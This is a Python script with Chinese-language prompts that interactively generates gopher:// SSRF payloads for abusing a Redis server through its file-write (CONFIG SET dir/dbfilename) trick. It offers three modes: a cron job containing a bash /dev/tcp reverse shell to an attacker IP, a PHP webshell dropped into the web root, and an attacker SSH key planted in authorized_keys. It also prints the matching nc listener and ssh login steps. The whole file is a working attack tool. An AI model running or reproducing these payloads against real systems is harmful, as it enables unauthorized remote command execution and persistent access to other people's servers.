# -*- coding: utf-8 -*-

from urllib.parse import quote_plus


class colors:
    reset = "\033[0m"
    red = "\033[31m"
    green = "\033[32m"
    orange = "\033[33m"
    blue = "\033[34m"


def Redis():
    def get_Redis_ReverseShell():
        print(
            "\033[31m" + "\n============\n"
            "警告：计划任务几乎不可能成功！\n"
            "1. 需要确保 Redis 运行用户有写入权限；\n"
            "2. 写入系统级计划任务时，只有当 Redis 运行用户是 root，cron 才可能执行；\n"
            "3. 成功写入任务，文件中通常会包含 Redis 生成的二进制杂乱数据，导致无法正常执行。\n"
            "============" + "\033[0m"
        )

        print("\033[96m" + "\n  1) 手动输入反弹 Shell 命令" + "\033[0m")
        print("\033[96m" + "  2) 默认反弹 Shell 命令" + "\033[0m")
        while True:
            cho = input("\033[96m" + "请输入数字 (1/2)：" + "\033[0m")
            if cho in ("1", "2"):
                break

        if cho == "1":
            cmd = input("\033[96m" + "输入反弹 Shell 命令: " + "\033[0m")
            port = "9090"
        else:
            server = input(
                "\033[96m" + "你的攻击机 IP (默认是 127.0.0.1): " + "\033[0m"
            )
            port = input("\033[96m" + "你的攻击机监听端口 (默认是 9090): " + "\033[0m")
            if not server:
                server = "127.0.0.1"
            if not port:
                port = "9090"
            cmd = 'bash -c "sh -i >& /dev/tcp/' + server + "/" + port + ' 0>&1"'

        print("\033[96m" + "\n请选择计划任务存储路径" + "\033[0m")
        print(
            "\033[96m  1) /var/spool/cron/crontabs/（写入到指定用户的个人计划任务）\033[0m"
        )
        print("\033[96m  2) /etc/cron.d/（写入系统级计划任务）\033[0m")
        print("\033[96m" + "  3) 其它" + "\033[0m")
        while True:
            cho = input("\033[96m" + "请输入数字 (1/2/3)：" + "\033[0m")
            if cho in ("1", "2", "3"):
                break

        if cho == "1":
            crontab_dir = "/var/spool/cron/crontabs/"
            crontab_filename = input(
                "\033[96m" + "计划任务文件名 (默认是 redis): " + "\033[0m"
            )
            cmd = "*/1 * * * * " + cmd
        if cho == "2":
            crontab_dir = "/etc/cron.d/"
            while True:
                crontab_filename = input(
                    "\033[96m" + "计划任务文件名 (不可为空): " + "\033[0m"
                ).strip()
                if crontab_filename:
                    break
            crontab_user = input(
                "\033[96m" + "执行该计划任务的用户名 (默认是 root): " + "\033[0m"
            )
            if not crontab_user:
                crontab_user = "root"
            cmd = "*/1 * * * * " + crontab_user + " " + cmd
        if cho == "3":
            while True:
                crontab_dir = input(
                    "\033[96m" + "计划任务存储路径 (不可为空): " + "\033[0m"
                ).strip()
                if crontab_dir:
                    break
            while True:
                crontab_filename = input(
                    "\033[96m" + "计划任务文件名 (不可为空): " + "\033[0m"
                ).strip()
                if crontab_filename:
                    break
            crontab_user = input(
                "\033[96m" + "执行该计划任务的用户名 (可以为空): " + "\033[0m"
            )
            cmd = "*/1 * * * * " + crontab_user + cmd

        password = input("\033[96m" + "\nRedis 密码 (默认为空): " + "\033[0m") or ""

        if not crontab_dir:
            crontab_dir = "/var/spool/cron/crontabs/"
        if not crontab_dir.endswith("/"):
            crontab_dir += "/"
        if not crontab_filename:
            crontab_filename = "redis"

        cmd = "\n\n" + cmd + "\n\n"
        len_cmd = len(cmd)
        payload = (
            "*1\r\n"
            "$8\r\n"
            "flushall\r\n"
            "*3\r\n"
            "$3\r\n"
            "SET\r\n"
            "$1\r\n"
            "1\r\n"
            f"${len_cmd}\r\n"
            f"{cmd}\r\n"
            "*4\r\n"
            "$6\r\n"
            "CONFIG\r\n"
            "$3\r\n"
            "SET\r\n"
            "$3\r\n"
            "dir\r\n"
            f"${len(crontab_dir)}\r\n"
            f"{crontab_dir}\r\n"
            "*4\r\n"
            "$6\r\n"
            "CONFIG\r\n"
            "$3\r\n"
            "SET\r\n"
            "$10\r\n"
            "dbfilename\r\n"
            f"${len(crontab_filename)}\r\n"
            f"{crontab_filename}\r\n"
            "*1\r\n"
            "$4\r\n"
            "SAVE\r\n"
            "QUIT\r\n"
        )

        authPrePayload = (
            """*2\r
$4\r
AUTH\r
$"""
            + str(len(password))
            + """\r
"""
            + str(password)
            + """\r
"""
        )
        if password != "":
            payload = authPrePayload + payload
        finalpayload = (
            quote_plus(payload)
            .replace("+", "%20")
            .replace("%2F", "/")
            .replace("%25", "%")
            .replace("%3A", ":")
        )
        print("\033[93m" + "\n用于反弹 Shell 的 gopher 链接如下: \n" + "\033[0m")
        print("\033[04m" + "gopher://127.0.0.1:6379/_" + finalpayload + "\033[0m")
        print(
            "\033[01m"
            + "\n记得注入前先在攻击机监听端口，例如：`nc -lvvp "
            + port
            + "`"
            + "\033[0m"
        )

    def get_Redis_PHPShell():
        print(
            "\033[31m" + "\n============\n"
            "前提：\n"
            "1. 知道网站根目录绝对路径；\n"
            "2. Redis 运行用户在网站根目录具有写权限；\n"
            "3. 写入后的文件可能没有执行权限。\n"
            "============" + "\033[0m"
        )

        web_root_location = input(
            "\033[96m" + "\n网站根目录 (默认是 /var/www/html): " + "\033[0m"
        )
        filename = input("\033[96m" + "文件名 (默认是 shell.php): " + "\033[0m")
        php_payload = input(
            "\033[96m" + "要写入的文件内容 (默认是 PHP WebShell): " + "\033[0m"
        )
        password = input("\033[96m" + "\nRedis 密码 (默认为空): " + "\033[0m") or ""

        default = "<?php system($_GET['cmd']); ?>"
        if not php_payload:
            print("\033[93m" + "\n将要写入的文件内容是:", default + "\033[0m")
            php_payload = default
        if not web_root_location:
            web_root_location = "/var/www/html"
        if not filename:
            filename = "shell.php"

        payload = (
            """*1\r
$8\r
flushall\r
*3\r
$3\r
set\r
$1\r
1\r
$"""
            + str(len(php_payload) + 4)
            + """\r


"""
            + php_payload
            + """

\r
*4\r
$6\r
config\r
$3\r
set\r
$3\r
dir\r
$"""
            + str(len(web_root_location))
            + """\r
"""
            + web_root_location
            + """\r
*4\r
$6\r
config\r
$3\r
set\r
$10\r
dbfilename\r
$"""
            + str(len(filename))
            + """\r
"""
            + filename
            + """\r
*1\r
$4\r
save\r
quit\r
"""
        )
        authPrePayload = (
            """*2\r
$4\r
AUTH\r
$"""
            + str(len(password))
            + """\r
"""
            + str(password)
            + """\r
"""
        )
        if password != "":
            payload = authPrePayload + payload

        finalpayload = (
            quote_plus(payload)
            .replace("+", "%20")
            .replace("%2F", "/")
            .replace("%25", "%")
            .replace("%3A", ":")
        )
        print("\033[93m" + "\n用于反弹 Shell 的 gopher 链接如下: \n" + "\033[0m")
        print("\033[04m" + "gopher://127.0.0.1:6379/_" + finalpayload + "\033[0m")
        if not php_payload:
            print(
                "\033[01m"
                + "\n可以在浏览器中输入 `http://<受害者IP>/shell.php?cmd=id` 进行验证"
                + "\033[0m"
            )

    def write_SSH_PublicKey():
        print(
            "\033[31m" + "\n============\n"
            "前提：\n"
            "1. Redis 运行用户对目标路径具有写权限；\n"
            "2. root 用户公钥存储目录在 /root/.ssh；\n"
            "3. 普通用户公钥存储目录在 /home/user/.ssh；\n"
            "4. .ssh 目录需要受害者用户先执行 ssh-keygen 命令才会生成的（或手动创建）；\n"
            "5. 若想要以 root 用户连接，受害主机的 SSH 配置需要启用允许 root 登录；\n"
            "6. 特别注意：攻击者需要根据 authorized_keys 文件的拥有者进行对应的用户连接，比如 authorized_keys 现在的拥有者是 redis，攻击者就不能进行 root 用户连接！！这里 authorized_keys 的拥有者是 Redis 运行用户，因为是 Redis 运行用户创建了它（所以，你如果不知道 Redis 运行用户是谁，也一样连接不了，通常默认是 redis）。\n"
            "============" + "\033[0m"
        )

        while True:
            pub = (
                "\n\n"
                + input(
                    "\033[96m"
                    + "\n请输入攻击机生成的 SSH 公钥 (不可为空): "
                    + "\033[0m"
                )
                + "\n\n"
            )
            if pub:
                break

        file_dir = input(
            "\033[96m" + "公钥存储路径 (默认是 /home/redis/.ssh): " + "\033[0m"
        )
        filename = input(
            "\033[96m" + "公钥存储文件名 (默认是 authorized_keys): " + "\033[0m"
        )
        password = input("\033[96m" + "\nRedis 密码 (默认为空): " + "\033[0m") or ""

        if not file_dir:
            file_dir = "/home/redis/.ssh/"
        if not filename:
            filename = "authorized_keys"

        payload = (
            """*1\r
$8\r
flushall\r
*3\r
$3\r
set\r
$1\r
1\r
$"""
            + str(len(pub))
            + """\r
"""
            + pub
            + """\r
*4\r
$6\r
config\r
$3\r
set\r
$3\r
dir\r
$"""
            + str(len(file_dir))
            + """\r
"""
            + file_dir
            + """\r
*4\r
$6\r
config\r
$3\r
set\r
$10\r
dbfilename\r
$"""
            + str(len(filename))
            + """\r
"""
            + filename
            + """\r
*1\r
$4\r
save\r
quit\r
"""
        )
        authPrePayload = (
            """*2\r
$4\r
AUTH\r
$"""
            + str(len(password))
            + """\r
"""
            + str(password)
            + """\r
"""
        )
        if password != "":
            payload = authPrePayload + payload

        finalpayload = (
            quote_plus(payload)
            .replace("+", "%20")
            .replace("%2F", "/")
            .replace("%25", "%")
            .replace("%3A", ":")
        )
        print("\033[93m" + "\n用于写入 SSH 公钥的 gopher 链接如下: \n" + "\033[0m")
        print("\033[04m" + "gopher://127.0.0.1:6379/_" + finalpayload + "\033[0m")
        print(
            "\033[01m"
            + "\n攻击机输入 `ssh -i ~/.ssh/id_rsa redis@受害者IP` 进行验证"
            + "\033[0m"
        )

    print()
    print("\033[93m  1) 反弹 Shell\033[0m")
    print("\033[93m  2) WebShell\033[0m")
    print("\033[93m  3) 写入 SSH 公钥\033[0m")

    while True:
        choice = input("\033[93m请输入数字 (1/2/3)：\033[0m").strip()
        if choice in ("1", "2", "3"):
            break

    if choice == "1":
        get_Redis_ReverseShell()
    elif choice == "2":
        get_Redis_PHPShell()
    elif choice == "3":
        write_SSH_PublicKey()


if __name__ == "__main__":
    Redis()
